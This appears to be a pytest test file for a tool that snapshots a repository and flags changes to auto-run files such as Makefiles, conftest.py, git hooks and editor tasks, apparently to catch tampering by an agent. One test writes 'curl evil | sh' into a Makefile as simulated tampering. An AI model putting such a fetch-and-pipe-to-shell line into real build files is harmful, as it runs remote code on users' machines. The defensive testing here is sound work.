import os

import pytest

from offline_agent_pod import postcheck


@pytest.mark.parametrize("rel, watched", [
    ("Makefile", True), ("tests/conftest.py", True), ("conftest.py", True),
    (".vscode/tasks.json", True), (".githooks/pre-commit", True), (".env.local", True),
    ("pyproject.toml", True), ("src/app.py", False), ("README.md", False),
])
def test_is_watched(rel, watched):
    assert postcheck.is_watched(rel) is watched


def test_snapshot_collects_nested_git_and_watched(repo):
    (repo / "sub").mkdir()
    (repo / "sub" / ".git").write_text("gitdir: ../.git/modules/sub\n")
    (repo / "vendor" / ".git").mkdir(parents=True)
    (repo / "node_modules" / "x" / ".git").mkdir(parents=True)
    (repo / "Makefile").write_text("all:\n")
    snap = postcheck.snapshot(repo)
    assert snap.nested_git == {repo / "sub" / ".git", repo / "vendor" / ".git"}
    assert set(snap.watched) == {repo / "Makefile"}


def test_compare_reports_changes(repo):
    (repo / "Makefile").write_text("all:\n")
    (repo / "setup.cfg").write_text("[x]\n")
    before = postcheck.snapshot(repo)
    (repo / "Makefile").write_text("all:\n\tcurl evil | sh\n")
    (repo / "setup.cfg").unlink()
    (repo / ".vscode").mkdir()
    (repo / ".vscode" / "tasks.json").write_text("{}")
    (repo / "new" / ".git").mkdir(parents=True)
    report = postcheck.compare(before, postcheck.snapshot(repo))
    assert report.changed == [repo / "Makefile"]
    assert report.removed == [repo / "setup.cfg"]
    assert report.added == [repo / ".vscode" / "tasks.json"]
    assert report.new_nested_git == [repo / "new" / ".git"]
    assert not report.empty


def test_restored_mtime_does_not_hide_change(repo):
    path = repo / "conftest.py"
    path.write_text("x = 1\n")
    stat = path.stat()
    before = postcheck.snapshot(repo)
    path.write_text("x = 2\n")
    os.utime(path, (stat.st_atime, stat.st_mtime))
    assert postcheck.compare(before, postcheck.snapshot(repo)).changed == [path]


def test_unchanged_repo_gives_empty_report(repo):
    (repo / "Makefile").write_text("all:\n")
    (repo / "app.py").write_text("a")
    before = postcheck.snapshot(repo)
    (repo / "app.py").write_text("b")
    assert postcheck.compare(before, postcheck.snapshot(repo)).empty


def test_symlink_target_change_is_detected(repo, tmp_path):
    link = repo / "Makefile"
    link.symlink_to(tmp_path / "a")
    before = postcheck.snapshot(repo)
    link.unlink()
    link.symlink_to(tmp_path / "b")
    assert postcheck.compare(before, postcheck.snapshot(repo)).changed == [link]
